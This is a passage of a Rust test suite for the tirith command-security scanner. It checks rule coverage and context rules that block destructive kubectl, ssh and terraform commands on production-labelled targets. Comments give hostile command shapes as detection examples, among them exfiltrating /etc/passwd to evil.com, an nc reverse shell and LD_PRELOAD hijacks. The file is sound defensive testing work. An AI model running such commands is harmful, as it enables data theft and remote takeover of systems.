    // Command-card attestation rules (M11 ch1)
    CommandCardVerified, CommandCardUnverified, CommandCardMismatch,
    // Repo command-manifest rules (M11 ch2)
    RepoCommandUnknown, RepoCommandDangerousPattern,
    // Honeytoken / canary rule (M11 ch3, D3)
    CanaryTokenTouched,
    // Paste-provenance rule (M12 ch1)
    PasteSourceMismatch,
    // AI-config drift rules (M13 ch5)
    AiConfigHiddenInstructionAdded, AiConfigToolUseEscalation,
    // Cross-event correlation rules (W7)
    SecretWriteThenNetwork, DependencyChangeThenNetwork, DeleteThenForcePush, MassFileDeletion,
    // Scan-coverage incompleteness (A2)
    AnalysisIncomplete,
    // Installed-distribution integrity (B5)
    PythonInstalledIntegrityViolation,
    // Python startup-hook execution (B6)
    PythonStartupHookSuspicious, PythonStartupHookCrossRuntime,
    // Native import-execution chain (B7)
    NativeImportExecutionChain,
    // Artifact/member known-malicious hash match (B8 + DB-D, feature-gated)
    ArtifactKnownMalicious,
    // Wheel structurally rejected by the hardened reader (B8, externally triggered)
    WheelStructurallyRejected,
    // Package-firewall download-vs-expected hash mismatch (D3, externally triggered)
    ArtifactDownloadIntegrityMismatch,
    // Package-firewall release differential anomaly (F2, externally triggered)
    ArtifactReleaseAnomaly,
}

/// Verify ALL_RULE_IDS stays in sync with the RuleId enum (the variant count is
/// enum-derived via the compile-time-enforced [`all_rule_id_variants`]).
#[test]
fn test_rule_id_list_is_complete() {
    let _global = isolate_fixture_state();
    let all_variants = all_rule_id_variants();
    let all_rule_set: HashSet<&str> = ALL_RULE_IDS.iter().copied().collect();

    for variant in &all_variants {
        let serialized = variant.to_string();
        assert!(
            all_rule_set.contains(serialized.as_str()),
            "RuleId::{variant:?} serializes to '{serialized}' but is missing from ALL_RULE_IDS constant"
        );
    }

    // Count must match — catches a stale/extra entry in the const.
    assert_eq!(
        ALL_RULE_IDS.len(),
        all_variants.len(),
        "ALL_RULE_IDS has {} entries but the RuleId enum has {} variants",
        ALL_RULE_IDS.len(),
        all_variants.len()
    );
}

#[test]
fn test_no_url_rules_have_no_url_fixtures() {
    let _global = isolate_fixture_state();
    // Rules that fire with no URL — they need their own tier-1 pattern (not :// or git@).
    let no_url_rules: HashSet<&str> = [
        "dotfile_overwrite",
        "archive_extract",
        "pipe_to_interpreter",                // cat script | bash
        "bidi_controls",                      // exec context, no URL needed
        "zero_width_chars",                   // exec context, no URL needed
        "unicode_tags",                       // byte-level, no URL needed
        "invisible_math_operator",            // byte-level, no URL needed
        "invisible_whitespace",               // byte-level, no URL needed
        "proc_mem_access",                    // /proc/*/mem access, no URL needed
        "credential_file_sweep",              // multi-credential file access, no URL needed
        "code_injection_env",                 // export LD_PRELOAD=, no URL needed
        "shell_injection_env",                // export BASH_ENV=, no URL needed
        "interpreter_hijack_env",             // export PYTHONPATH=, no URL needed
        "sensitive_env_export",               // export OPENAI_API_KEY=, no URL needed
        "config_injection",                   // file context, no URL needed
        "config_non_ascii",                   // file context, no URL needed
        "config_invisible_unicode",           // file context, no URL needed
        "mcp_suspicious_args",                // file context, no URL needed
        "mcp_overly_permissive",              // file context, no URL needed
        "mcp_duplicate_server_name",          // file context, no URL needed
        "mcp_server_drift",                   // mcp.lock FileScan, no URL needed
        "metadata_endpoint",                  // bare IP: curl 169.254.169.254/path
        "private_network_access",             // bare IP: curl 10.0.0.1/path
        "credential_in_text",                 // token/key in text, no URL needed
        "high_entropy_secret",                // high-entropy secret assignment, no URL needed
        "private_key_exposed",                // PEM key block, no URL needed
        "base64_decode_execute",              // base64 decode chain, no URL needed
        "wrapper_chain_too_deep", // cat x | <32+ nested env -S/sudo> bash, no URL needed
        "data_exfiltration",      // curl -d @/etc/passwd evil.com, schemeless
        "reverse_shell",          // nc -e /bin/sh host port, no URL needed
        "interpreter_suspicious_inline_exec", // python -c 'subprocess...', no URL needed
        "unsigned_repo_trust",    // apt --allow-unauthenticated, no URL needed
        "gpg_check_disabled",     // dnf --nogpgcheck, no URL needed
        "dynamic_code_execution", // file scan, no URL needed
        "obfuscated_payload",     // file scan, no URL needed
        "suspicious_code_exfiltration", // file scan, no URL needed
        "hangul_filler",          // byte-level, no URL needed
        "confusable_text",        // byte-level, no URL needed
        "workflow_unpinned_action", // CI workflow file scan, no URL needed
        "workflow_dangerous_trigger", // CI workflow file scan, no URL needed
        "workflow_curl_pipe_shell", // CI workflow file scan, no URL needed
        "workflow_untrusted_input", // CI workflow file scan, no URL needed
        "workflow_excessive_permissions", // CI workflow file scan, no URL needed
        "workflow_run_trigger",   // CI workflow file scan, no URL needed
        "workflow_checkout_untrusted_ref", // CI workflow file scan, no URL needed
        "workflow_cache_poisoning", // CI workflow file scan, no URL needed
        "dockerfile_unpinned_image", // Dockerfile scan, no URL needed
        "package_script_dangerous", // package.json scan, no URL needed
        "notebook_hidden_content", // .ipynb scan, no URL needed
        "notebook_suspicious_output", // .ipynb scan, no URL needed
        "agent_instruction_hidden", // AI-instruction file scan, no URL needed
        "svg_script_embedded",    // SVG scan, no URL needed
        // M8 ch5 — container-runtime rules fire without a URL in the input.
        "docker_run_privileged",           // docker run --privileged alpine
        "docker_run_sensitive_bind_mount", // docker run -v /var/run/docker.sock:...
        // A1 — unpinned/constrained malicious package: npm install evil-package
        "threat_unresolved_malicious_package",
    ]
    .into_iter()
    .collect();

    fn input_has_url(input: &str) -> bool {
        input.contains("://") || input.contains("git@")
    }

    let all_fixtures = load_all_fixtures();

    let mut has_no_url_fixture: HashSet<String> = HashSet::new();
    for (_, fixture) in &all_fixtures {
        if fixture.expected_action == "allow" {
            continue;
        }
        if !input_has_url(&fixture.input) {
            for rule in &fixture.expected_rules {
                has_no_url_fixture.insert(rule.clone());
            }
        }
    }

    let missing: Vec<&&str> = no_url_rules
        .iter()
        .filter(|rule| !has_no_url_fixture.contains(**rule))
        .collect();

    assert!(
        missing.is_empty(),
        "Non-URL-dependent rules that lack a no-URL fixture (tier-1 gap risk):\n{}",
        missing
            .iter()
            .map(|r| format!("  - {r}"))
            .collect::<Vec<_>>()
            .join("\n")
    );
}

#[test]
fn test_extractor_ids_cover_rule_triggers() {
    let _global = isolate_fixture_state();
    let ids: HashSet<&str> = tirith_core::extract::extractor_ids()
        .iter()
        .copied()
        .collect();

    // Each rule category → the extractor IDs it needs to trigger tier-1.
    let required_extractors: Vec<(&str, &[&str])> = vec![
        // URL-based rules need at least one URL trigger
        ("hostname rules", &["standard_url"]),
        ("path rules", &["standard_url"]),
        (
            "transport rules",
            &[
                "standard_url",
                "curl",
                "wget",
                "httpie",
                "xh",
                "scp",
                "rsync",
            ],
        ),
        ("ecosystem rules", &["standard_url", "docker_command"]),
        // Command shape rules need their own patterns
        ("pipe-to-interpreter", &["pipe_to_interpreter"]),
        ("base64 decode-execute", &["base64_decode_execute"]),
        ("dotfile overwrite", &["dotfile_overwrite"]),
        ("archive extract", &["archive_extract_sensitive"]),
        ("install commands", &["install_command"]),
        // PowerShell rules
        (
            "powershell commands",
            &[
                "powershell_iwr",
                "powershell_irm",
                "powershell_invoke_webrequest",
                "powershell_invoke_restmethod",
                "powershell_invoke_expression",
            ],
        ),
        // Environment variable detection
        (
            "env var detection",
            &["env_var_dangerous", "env_var_hijack", "env_var_sensitive"],
        ),
        // Network destination detection
        ("metadata endpoint", &["metadata_endpoint"]),
        ("proc_mem_access", &["proc_mem_access"]),
        ("docker_remote_privesc", &["docker_remote_privesc"]),
        ("credential_file_sweep", &["credential_file_sweep"]),
        // Deception triggers
        ("punycode detection", &["punycode_domain"]),
        ("lookalike TLD", &["lookalike_tld"]),
        ("URL shortener", &["url_shortener"]),
        // Credential detection
        (
            "credential detection",
            &[
                "credential_known",
                "credential_private_key",
                "credential_generic",
            ],
        ),
    ];

    let mut missing = Vec::new();
    for (category, required) in &required_extractors {
        for extractor_id in *required {
            if !ids.contains(extractor_id) {
                missing.push(format!(
                    "{category}: missing extractor '{extractor_id}' in PATTERN_TABLE"
                ));
            }
        }
    }

    assert!(
        missing.is_empty(),
        "PATTERN_TABLE in build.rs is missing extractors needed by rule categories:\n{}",
        missing.join("\n  ")
    );
}

#[test]
fn test_tier1_does_not_gate_findings() {
    let _global = isolate_fixture_state();
    let all_fixtures = load_all_fixtures();
    let mut gated = Vec::new();

    for (file, fixture) in &all_fixtures {
        if fixture.expected_action == "allow" {
            continue;
        }

        let shell = fixture
            .shell
            .parse::<ShellType>()
            .unwrap_or(ShellType::Posix);

        let scan_context = match fixture.context.as_str() {
            "exec" => ScanContext::Exec,
            "paste" => ScanContext::Paste,
            "file" => ScanContext::FileScan,
            _ => continue,
        };

        let raw_bytes = fixture_raw_bytes(fixture, scan_context);

        let file_path = fixture.file_path.as_ref().map(std::path::PathBuf::from);

        let ctx = AnalysisContext {
            input: fixture.input.clone(),
            shell,
            scan_context,
            raw_bytes,
            interactive: true,
            cwd: None,
            file_path,
            repo_root: None,
            is_config_override: false,
            clipboard_html: None,
            card_ref: None,
            clipboard_source: tirith_core::clipboard::ClipboardSourceState::AbsentOrInvalid,
            python_inspect_inherited: false,
            cdpath_inherited: false,
            interactive_comments: fixture.interactive_comments,
        };

        let verdict = engine::analyze(&ctx);

        if verdict.tier_reached < 3 {
            gated.push(format!(
                "{file}:{} — tier_reached={}, expected_action={}, input={:?}",
                fixture.name, verdict.tier_reached, fixture.expected_action, fixture.input
            ));
        }
    }

    assert!(
        gated.is_empty(),
        "Tier-1 gated {} fixture(s) that should produce findings (security bug!):\n  {}",
        gated.len(),
        gated.join("\n  ")
    );
}

/// Non-ASCII in paste is only an analysis trigger: a paste of non-ASCII alone
/// (no URLs/commands) must resolve to Allow.
#[test]
fn test_non_ascii_paste_not_sole_warn() {
    let _global = isolate_fixture_state();
    let non_ascii_inputs = [
        "café au lait",
        "日本語テスト",
        "Ünïcödé",
        "こんにちは世界",
        "مرحبا",
        // #126: Japanese with an embedded Latin word + ideographic period / fullwidth Latin.
        "Rustを使う。",
        "RustのＡＰＩを呼ぶ",
        // #134: a local path whose filename segment is a non-English (Cyrillic) word.
        "/tmp/backup_сервер.log",
    ];

    for input in &non_ascii_inputs {
        let raw_bytes = input.as_bytes().to_vec();
        let ctx = AnalysisContext {
            input: input.to_string(),
            shell: ShellType::Posix,
            scan_context: ScanContext::Paste,
            raw_bytes: Some(raw_bytes),
            interactive: true,
            cwd: None,
            file_path: None,
            repo_root: None,
            is_config_override: false,
            clipboard_html: None,
            card_ref: None,
            clipboard_source: tirith_core::clipboard::ClipboardSourceState::AbsentOrInvalid,
            python_inspect_inherited: false,
            cdpath_inherited: false,
            interactive_comments: true,
        };
        let verdict = engine::analyze(&ctx);
        assert_eq!(
            verdict.action,
            Action::Allow,
            "Non-ASCII paste '{}' should not produce WARN/BLOCK by itself, got {:?} with findings: {:?}",
            input,
            verdict.action,
            verdict.findings.iter().map(|f| &f.rule_id).collect::<Vec<_>>()
        );
    }
}

/// The tier-1 regex must match every name in the shared `INTERPRETERS`
/// constant — drift between the tier-1 gate (build.rs) and the tier-3
/// detection (command.rs) would silently gate real attacks.
#[test]
fn test_tier1_matches_all_interpreters() {
    let _global = isolate_fixture_state();
    use tirith_core::extract::{tier1_scan, ScanContext};
    use tirith_core::rules::command::INTERPRETERS;

    for name in INTERPRETERS {
        let input = format!("cat /tmp/s.sh | {}", name);
        assert!(
            tier1_scan(&input, ScanContext::Exec),
            "Tier-1 scan does not match plain interpreter '{}' in '{}'",
            name,
            input
        );
    }

    assert!(
        tier1_scan("cat /tmp/s.sh | 'sudo' bash", ScanContext::Exec),
        "Tier-1 scan must match quoted wrapper 'sudo'"
    );
    assert!(
        tier1_scan(r#"cat /tmp/s.sh | "env" bash"#, ScanContext::Exec),
        "Tier-1 scan must match quoted wrapper \"env\""
    );

    assert!(
        tier1_scan("cat /tmp/s.sh | command sudo bash", ScanContext::Exec),
        "Tier-1 scan must match wrapper chain"
    );

    assert!(
        tier1_scan("cat /tmp/s.sh | $'bash'", ScanContext::Exec),
        "Tier-1 scan must match ANSI-C quoted interpreter"
    );

    assert!(
        tier1_scan("cat /tmp/s.sh | BASH", ScanContext::Exec),
        "Tier-1 scan must match uppercase interpreter"
    );

    // Versioned and implementation-suffixed names resolve to their
    // interpreter, and wrapped sinks reach the same rule.
    for sink in [
        "python3.12",
        "python2.7",
        "/usr/bin/python3.11",
        "pypy",
        "pypy3.10",
        "perl5.34.1",
        "php82",
        "ruby33",
        "nodejs",
        "lua5.4",
        "tclsh8.6",
        "bash-5.2",
        "ksh93",
        "nice -n 5 bash",
        "timeout 60 sh",
    ] {
        let input = format!("cat /tmp/s.sh | {sink}");
        assert!(
            tier1_scan(&input, ScanContext::Exec),
            "Tier-1 scan does not match '{input}'"
        );
    }
}

// Lab corpus safeguard: the `tirith lab` corpus (in the sibling `tirith` crate)
// doubles as a fixture set — every non-allow scenario must reach tier-3 and
// produce a finding, catching the `test_tier1_does_not_gate_findings` bug class.

#[derive(Debug, Deserialize)]
struct LabCorpusFile {
    #[serde(rename = "scenario")]
    scenarios: Vec<LabScenario>,
}

#[derive(Debug, Deserialize)]
#[allow(dead_code)]
struct LabScenario {
    name: String,
    description: String,
    input: String,
    context: String,
    #[serde(default = "default_lab_shell")]
    shell: String,
    expected_action: String,
    #[serde(default)]
    tags: Vec<String>,
    #[serde(default)]
    raw_bytes: Vec<u8>,
    /// G2 artifact-fixture scenarios. When either is set the scenario is driven by
    /// the artifact pipeline (built in the `tirith` CLI crate, where the wheel
    /// builder lives), NOT `engine::analyze`, so this engine-side safeguard skips
    /// it. Coverage for those scenarios lives in the `tirith` crate's
    /// `lab_artifact_scenarios` integration test.
    #[serde(default)]
    artifact_path: Option<String>,
    #[serde(default)]
    binary_fixture: Option<String>,
}

impl LabScenario {
    /// Whether this scenario is an artifact-fixture scenario (G2). These bypass the
    /// engine and so are excluded from `test_lab_corpus_reaches_tier3`.
    fn is_artifact_fixture(&self) -> bool {
        self.artifact_path.is_some() || self.binary_fixture.is_some()
    }
}

fn default_lab_shell() -> String {
    "posix".to_string()
}

#[test]
fn test_lab_corpus_reaches_tier3() {
    let _global = isolate_fixture_state();
    // Walk from `crates/tirith-core` into the sibling `tirith` crate's corpus.
    let path = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .unwrap()
        .join("tirith")
        .join("assets")
        .join("lab_corpus.toml");
    let content = fs::read_to_string(&path)
        .unwrap_or_else(|e| panic!("Failed to read {}: {}", path.display(), e));
    let file: LabCorpusFile = toml::from_str(&content)
        .unwrap_or_else(|e| panic!("Failed to parse {}: {}", path.display(), e));

    assert!(
        !file.scenarios.is_empty(),
        "lab_corpus.toml must define at least one scenario"
    );

    for scenario in &file.scenarios {
        // G2 artifact-fixture scenarios run through the artifact pipeline (built in
        // the `tirith` crate), not the engine, so this engine-side safeguard cannot
        // evaluate them; the `tirith` crate's `lab_artifact_scenarios` test does.
        if scenario.is_artifact_fixture() {
            continue;
        }

        // Shared `FromStr` impls (one parse table with `cli/lab.rs`); panic-on-unknown.
        let shell: ShellType = scenario.shell.parse().unwrap_or_else(|_| {
            panic!(
                "Lab scenario '{}': unknown shell '{}'",
                scenario.name, scenario.shell
            )
        });

        let scan_context: ScanContext = scenario.context.parse().unwrap_or_else(|_| {
            panic!(
                "Lab scenario '{}': unknown context '{}'",
                scenario.name, scenario.context
            )
        });

        let raw_bytes = match (scenario.raw_bytes.as_slice(), scan_context) {
            // Mirror `run_fixture`'s fallback: default raw bytes from input for
            // Paste and FileScan so they exercise the same byte path.
            ([], ScanContext::Paste | ScanContext::FileScan) => {
                Some(scenario.input.as_bytes().to_vec())
            }
            ([], _) => None,
            (bytes, _) => Some(bytes.to_vec()),
        };

        let ctx = AnalysisContext {
            input: scenario.input.clone(),
            shell,
            scan_context,
            raw_bytes,
            interactive: true,
            cwd: None,
            file_path: None,
            repo_root: None,
            is_config_override: false,
            clipboard_html: None,
            card_ref: None,
            clipboard_source: tirith_core::clipboard::ClipboardSourceState::AbsentOrInvalid,
            python_inspect_inherited: false,
            cdpath_inherited: false,
            interactive_comments: true,
        };

        let verdict = engine::analyze(&ctx);

        let expected: Action = scenario.expected_action.parse().unwrap_or_else(|_| {
            panic!(
                "Lab scenario '{}': unknown expected_action '{}'",
                scenario.name, scenario.expected_action
            )
        });

        // Bucket Warn/WarnAck together — both are user-visible warnings.
        let action_bucket = |a: Action| match a {
            Action::Warn | Action::WarnAck => Action::Warn,
            other => other,
        };
        assert_eq!(
            action_bucket(verdict.action),
            expected,
            "Lab scenario '{}': expected {:?} but engine returned {:?} ({} findings)",
            scenario.name,
            expected,
            verdict.action,
            verdict.findings.len()
        );

        // Core safeguard: a non-allow scenario must reach tier-3 AND produce a
        // finding, catching a refactor that gates a rule out of the hot path.
        if expected != Action::Allow {
            // Pin tier-3 explicitly (not just "some finding exists" — a byte-scan
            // finding could otherwise mask a tier-1/2 gating regression).
            assert!(
                verdict.tier_reached >= 3,
                "Lab scenario '{}' (expected {:?}): engine reached tier {} but the corpus requires tier-3 coverage",
                scenario.name,
                expected,
                verdict.tier_reached,
            );
            assert!(
                !verdict.findings.is_empty(),
                "Lab scenario '{}' (expected {:?}): tier-3 produced no findings — corpus has lost detection coverage",
                scenario.name,
                expected
            );
        }
    }
}

// M8 ch1 — context-rule integration tests. Exercise the block path by seeding a
// fake kube context (`KUBECONFIG`) + a context-labels file under a temp repo
// (`TIRITH_POLICY_ROOT` + a fake `.git` boundary). The shared guard serializes
// these mutations with every engine reader in this test binary and restores the
// exact incoming environment even when an assertion unwinds.

#[test]
fn context_rule_blocks_kubectl_delete_in_labeled_prod() {
    let mut global = isolate_fixture_state();

    let dir = tempfile::tempdir().unwrap();

    // Fake kubeconfig with current-context: prod-us-east.
    let kube_path = dir.path().join("kubeconfig");
    fs::write(
        &kube_path,
        "apiVersion: v1\nkind: Config\ncurrent-context: prod-us-east\n",
    )
    .unwrap();

    // Fake .git boundary + .tirith/ with a policy + a labels file marking
    // `prod-us-east` critical.
    fs::create_dir_all(dir.path().join(".git")).unwrap();
    let tirith_dir = dir.path().join(".tirith");
    fs::create_dir_all(&tirith_dir).unwrap();
    fs::write(
        tirith_dir.join("policy.yaml"),
        "context_guard_enabled: true\n",
    )
    .unwrap();
    fs::write(
        tirith_dir.join("context-labels.yaml"),
        "kube:prod-us-east: critical\n",
    )
    .unwrap();

    global.set_env("KUBECONFIG", &kube_path);
    global.set_env("TIRITH_POLICY_ROOT", dir.path());
    global.remove_env("TIRITH_CONTEXT_DETECT_DISABLE");
    tirith_core::context_detect::invalidate_cache();

    let ctx = AnalysisContext {
        input: "kubectl delete namespace payments".to_string(),
        shell: ShellType::Posix,
        scan_context: ScanContext::Exec,
        raw_bytes: None,
        interactive: true,
        cwd: Some(dir.path().display().to_string()),
        file_path: None,
        repo_root: None,
        is_config_override: false,
        clipboard_html: None,
        card_ref: None,
        clipboard_source: tirith_core::clipboard::ClipboardSourceState::AbsentOrInvalid,
        python_inspect_inherited: false,
        cdpath_inherited: false,
        interactive_comments: true,
    };

    let verdict = engine::analyze(&ctx);

    let context_finding = verdict.findings.iter().find(|f| {
        matches!(
            f.rule_id,
            tirith_core::verdict::RuleId::ContextProdDestructiveCommand
        )
    });
    assert!(
        context_finding.is_some(),
        "expected ContextProdDestructiveCommand finding; got: {:?}",
        verdict
            .findings
            .iter()
            .map(|f| format!("{}: {}", f.rule_id, f.title))
            .collect::<Vec<_>>(),
    );
    assert_eq!(verdict.action, Action::Block);
}

#[test]
fn context_rule_allows_kubectl_get_in_labeled_prod() {
    let mut global = isolate_fixture_state();

    let dir = tempfile::tempdir().unwrap();
    let kube_path = dir.path().join("kubeconfig");
    fs::write(
        &kube_path,
        "apiVersion: v1\nkind: Config\ncurrent-context: prod-us-east\n",
    )
    .unwrap();
    fs::create_dir_all(dir.path().join(".git")).unwrap();
    let tirith_dir = dir.path().join(".tirith");
    fs::create_dir_all(&tirith_dir).unwrap();
    fs::write(
        tirith_dir.join("policy.yaml"),
        "context_guard_enabled: true\n",
    )
    .unwrap();
    fs::write(
        tirith_dir.join("context-labels.yaml"),
        "kube:prod-us-east: critical\n",
    )
    .unwrap();

    global.set_env("KUBECONFIG", &kube_path);
    global.set_env("TIRITH_POLICY_ROOT", dir.path());
    global.remove_env("TIRITH_CONTEXT_DETECT_DISABLE");
    tirith_core::context_detect::invalidate_cache();

    let ctx = AnalysisContext {
        input: "kubectl get pods -n payments".to_string(),
        shell: ShellType::Posix,
        scan_context: ScanContext::Exec,
        raw_bytes: None,
        interactive: true,
        cwd: Some(dir.path().display().to_string()),
        file_path: None,
        repo_root: None,
        is_config_override: false,
        clipboard_html: None,
        card_ref: None,
        clipboard_source: tirith_core::clipboard::ClipboardSourceState::AbsentOrInvalid,
        python_inspect_inherited: false,
        cdpath_inherited: false,
        interactive_comments: true,
    };

    let verdict = engine::analyze(&ctx);

    let context_findings: Vec<_> = verdict
        .findings
        .iter()
        .filter(|f| {
            matches!(
                f.rule_id,
                tirith_core::verdict::RuleId::ContextProdDestructiveCommand
                    | tirith_core::verdict::RuleId::ContextProdWriteOperation
                    | tirith_core::verdict::RuleId::ContextProdCredentialChange
            )
        })
        .collect();
    assert!(
        context_findings.is_empty(),
        "read-only kubectl get must NOT fire any context rule; got: {:?}",
        context_findings
            .iter()
            .map(|f| f.rule_id.to_string())
            .collect::<Vec<_>>()
    );
}

// M8 ch2 — SSH context-rule integration tests. Mirror of M8 ch1: seed a temp
// `.tirith/ssh-host-labels.yaml` under a fake `.git`, then assert the rule blocks
// destructive inner commands and emits Info (→ Allow) for the bare-ssh case.

#[test]
fn ssh_rule_blocks_destructive_on_labeled_host() {
    let mut global = isolate_fixture_state();

    let dir = tempfile::tempdir().unwrap();
    fs::create_dir_all(dir.path().join(".git")).unwrap();
    let tirith_dir = dir.path().join(".tirith");
    fs::create_dir_all(&tirith_dir).unwrap();
    // SSH host-labels file with payments-prod-01 = critical.
    fs::write(
        tirith_dir.join("ssh-host-labels.yaml"),
        "payments-prod-01: critical\n",
    )
    .unwrap();

    global.set_env("TIRITH_POLICY_ROOT", dir.path());

    let ctx = AnalysisContext {
        input: "ssh payments-prod-01 'sudo systemctl restart payments'".to_string(),
        shell: ShellType::Posix,
        scan_context: ScanContext::Exec,
        raw_bytes: None,
        interactive: true,
        cwd: Some(dir.path().display().to_string()),
        file_path: None,
        repo_root: None,
        is_config_override: false,
        clipboard_html: None,
        card_ref: None,
        clipboard_source: tirith_core::clipboard::ClipboardSourceState::AbsentOrInvalid,
        python_inspect_inherited: false,
        cdpath_inherited: false,
        interactive_comments: true,
    };
    let verdict = engine::analyze(&ctx);

    let ssh_finding = verdict.findings.iter().find(|f| {
        matches!(
            f.rule_id,
            tirith_core::verdict::RuleId::SshRemoteDestructiveOnLabeledHost
        )
    });
    assert!(
        ssh_finding.is_some(),
        "expected SshRemoteDestructiveOnLabeledHost; got: {:?}",
        verdict
            .findings
            .iter()
            .map(|f| format!("{}: {}", f.rule_id, f.title))
            .collect::<Vec<_>>(),
    );
    assert_eq!(verdict.action, Action::Block);
}

#[test]
fn ssh_rule_emits_info_on_bare_labeled_host() {
    let mut global = isolate_fixture_state();

    let dir = tempfile::tempdir().unwrap();
    fs::create_dir_all(dir.path().join(".git")).unwrap();
    let tirith_dir = dir.path().join(".tirith");
    fs::create_dir_all(&tirith_dir).unwrap();
    fs::write(
        tirith_dir.join("ssh-host-labels.yaml"),
        "payments-prod-01: critical\n",
    )
    .unwrap();

    global.set_env("TIRITH_POLICY_ROOT", dir.path());

    let ctx = AnalysisContext {
        input: "ssh payments-prod-01".to_string(),
        shell: ShellType::Posix,
        scan_context: ScanContext::Exec,
        raw_bytes: None,
        interactive: true,
        cwd: Some(dir.path().display().to_string()),
        file_path: None,
        repo_root: None,
        is_config_override: false,
        clipboard_html: None,
        card_ref: None,
        clipboard_source: tirith_core::clipboard::ClipboardSourceState::AbsentOrInvalid,
        python_inspect_inherited: false,
        cdpath_inherited: false,
        interactive_comments: true,
    };
    let verdict = engine::analyze(&ctx);

    let info_finding = verdict.findings.iter().find(|f| {
        matches!(
            f.rule_id,
            tirith_core::verdict::RuleId::SshRemoteShellOnLabeledHost
        )
    });
    assert!(
        info_finding.is_some(),
        "expected SshRemoteShellOnLabeledHost; got: {:?}",
        verdict
            .findings
            .iter()
            .map(|f| format!("{}: {}", f.rule_id, f.title))
            .collect::<Vec<_>>(),
    );
    // Info severity maps to Allow.
    assert_eq!(verdict.action, Action::Allow);
}

#[test]
fn ssh_rule_allows_unlabeled_host_with_destructive_inner() {
    let mut global = isolate_fixture_state();

    let dir = tempfile::tempdir().unwrap();
    fs::create_dir_all(dir.path().join(".git")).unwrap();
    let tirith_dir = dir.path().join(".tirith");
    fs::create_dir_all(&tirith_dir).unwrap();
    fs::write(
        tirith_dir.join("ssh-host-labels.yaml"),
        "payments-prod-01: critical\n",
    )
    .unwrap();

    global.set_env("TIRITH_POLICY_ROOT", dir.path());

    // Different host name — not in the labels file.
    let ctx = AnalysisContext {
        input: "ssh dev-host 'sudo systemctl restart x'".to_string(),
        shell: ShellType::Posix,
        scan_context: ScanContext::Exec,
        raw_bytes: None,
        interactive: true,
        cwd: Some(dir.path().display().to_string()),
        file_path: None,
        repo_root: None,
        is_config_override: false,
        clipboard_html: None,
        card_ref: None,
        clipboard_source: tirith_core::clipboard::ClipboardSourceState::AbsentOrInvalid,
        python_inspect_inherited: false,
        cdpath_inherited: false,
        interactive_comments: true,
    };
    let verdict = engine::analyze(&ctx);

    let ssh_findings: Vec<_> = verdict
        .findings
        .iter()
        .filter(|f| {
            matches!(
                f.rule_id,
                tirith_core::verdict::RuleId::SshRemoteDestructiveOnLabeledHost
                    | tirith_core::verdict::RuleId::SshRemoteShellOnLabeledHost
            )
        })
        .collect();
    assert!(
        ssh_findings.is_empty(),
        "unlabeled host must NOT fire any SSH rule; got: {:?}",
        ssh_findings
            .iter()
            .map(|f| f.rule_id.to_string())
            .collect::<Vec<_>>()
    );
}

// M8 ch3 — IaC apply-gate integration tests. Inject a temp `state_dir()` via
// `XDG_STATE_HOME` so the plan-hash store is test-scoped, then exercise
// `IacApplyWithoutPlan` / `IacPlanHashMismatch`.

#[test]
fn iac_rule_blocks_apply_without_plan_when_policy_on() {
    let mut global = isolate_fixture_state();

    let dir = tempfile::tempdir().unwrap();
    fs::create_dir_all(dir.path().join(".git")).unwrap();
    let tirith_dir = dir.path().join(".tirith");
    fs::create_dir_all(&tirith_dir).unwrap();
    fs::write(
        tirith_dir.join("policy.yaml"),
        "iac_require_plan_before_apply: true\n",
    )
    .unwrap();

    global.set_env("TIRITH_POLICY_ROOT", dir.path());

    let ctx = AnalysisContext {
        input: "terraform apply".to_string(),
        shell: ShellType::Posix,
        scan_context: ScanContext::Exec,
        raw_bytes: None,
        interactive: true,
        cwd: Some(dir.path().display().to_string()),
        file_path: None,
        repo_root: None,
        is_config_override: false,
        clipboard_html: None,
        card_ref: None,
        clipboard_source: tirith_core::clipboard::ClipboardSourceState::AbsentOrInvalid,
        python_inspect_inherited: false,
        cdpath_inherited: false,
        interactive_comments: true,
    };
    let verdict = engine::analyze(&ctx);

    let iac_finding = verdict
        .findings
        .iter()
        .find(|f| matches!(f.rule_id, tirith_core::verdict::RuleId::IacApplyWithoutPlan));
    assert!(
        iac_finding.is_some(),
        "expected IacApplyWithoutPlan finding; got: {:?}",
        verdict
            .findings
            .iter()
            .map(|f| format!("{}: {}", f.rule_id, f.title))
            .collect::<Vec<_>>(),
    );
    assert_eq!(verdict.action, Action::Block);
}

#[test]
fn iac_rule_blocks_plan_hash_mismatch_when_policy_on() {
    let mut global = isolate_fixture_state();

    let dir = tempfile::tempdir().unwrap();
    fs::create_dir_all(dir.path().join(".git")).unwrap();
    let tirith_dir = dir.path().join(".tirith");
    fs::create_dir_all(&tirith_dir).unwrap();
    fs::write(
        tirith_dir.join("policy.yaml"),
        "iac_require_plan_before_apply: true\n",
    )
    .unwrap();

    // A plan file with no recorded hash (we never call `record_plan_hash` here).
    let plan_path = dir.path().join("tfplan");
    fs::write(&plan_path, b"NOT A REAL TF PLAN BUT NOT EMPTY").unwrap();

    // Temp XDG_STATE_HOME so this can't match a real recorded hash on the dev machine.
    let state_dir = dir.path().join("state");
    fs::create_dir_all(&state_dir).unwrap();
    global.set_env("TIRITH_POLICY_ROOT", dir.path());
    global.set_env("XDG_STATE_HOME", &state_dir);

    let ctx = AnalysisContext {
        input: format!("terraform apply {}", plan_path.display()),
        shell: ShellType::Posix,
        scan_context: ScanContext::Exec,
        raw_bytes: None,
        interactive: true,
        cwd: Some(dir.path().display().to_string()),
        file_path: None,
        repo_root: None,
        is_config_override: false,
        clipboard_html: None,
        card_ref: None,
        clipboard_source: tirith_core::clipboard::ClipboardSourceState::AbsentOrInvalid,
        python_inspect_inherited: false,
        cdpath_inherited: false,
        interactive_comments: true,
    };
    let verdict = engine::analyze(&ctx);

    let mismatch_finding = verdict
        .findings
        .iter()
        .find(|f| matches!(f.rule_id, tirith_core::verdict::RuleId::IacPlanHashMismatch));
    assert!(
        mismatch_finding.is_some(),
        "expected IacPlanHashMismatch finding; got: {:?}",
        verdict
            .findings
            .iter()
            .map(|f| format!("{}: {}", f.rule_id, f.title))
            .collect::<Vec<_>>(),
    );
}

/// Regression (PR-127 #4): pin the full lifecycle — record hash, confirm no
/// mismatch on the unchanged file, modify it, confirm the mismatch then fires.
#[test]
fn iac_rule_detects_plan_modification_after_record() {
    use tirith_core::iac_plan::{self, PlanSummary};

    let mut global = isolate_fixture_state();

    let dir = tempfile::tempdir().unwrap();
    fs::create_dir_all(dir.path().join(".git")).unwrap();
    let tirith_dir = dir.path().join(".tirith");
    fs::create_dir_all(&tirith_dir).unwrap();
    fs::write(
        tirith_dir.join("policy.yaml"),
